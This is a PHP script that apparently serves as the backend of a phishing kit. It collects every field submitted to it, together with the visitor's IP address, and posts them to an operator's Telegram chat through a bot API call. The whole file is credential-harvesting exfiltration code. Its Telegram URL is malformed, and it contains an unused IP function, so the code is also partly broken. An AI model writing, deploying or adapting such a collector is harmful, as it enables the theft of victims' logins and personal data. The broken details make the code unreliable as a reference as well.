<?php
ini_set('display_errors', 1);
error_reporting(E_ALL);
$config = require 'config.php';
require("../libraries/UserInfo.php");
require_once('../libraries/geoplugin.class.php');
include "../setting/functions.php";

$botToken = $config['BOT_TOKEN'];
$chatId = $config['CHAT_ID'];
$ip = get_client_ip();
$message = "";
$rawInput = file_get_contents("php://input");
$jsonData = json_decode($rawInput, true);
$postData = !empty($jsonData) ? $jsonData : $_POST;

foreach ($postData as $key => $value) {
    if (!empty($value)) {
        $message .= htmlspecialchars($key) . ": " . htmlspecialchars($value) . "\n";
    }
}

function getUserIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        return $_SERVER['HTTP_CLIENT_IP'];
    }
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ips = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        return trim($ips[0]);
    }
    return $_SERVER['REMOTE_ADDR'] ?? 'UNKNOWN';
}

$userIP = get_client_ip();
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'UNKNOWN';

$rocket = "\u{1F680}";
$sparkles = "\u{2728}";
$emojiReady = "🌐";

$fullMessage = "<b>{$emojiReady} IP: {$userIP}</b>\n{$rocket} <b>Data:</b>\n{$message}";

$url = "https://telegram.org{$botToken}/sendMessage";

$data = [
    'chat_id' => $chatId,
    'text' => $fullMessage,
    'parse_mode' => "HTML",
];

$ch = curl_init($url);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
$result = curl_exec($ch);
curl_close($ch);

echo $result ? json_encode(['success' => 'Message sent']) : json_encode(['error' => 'Failed']);
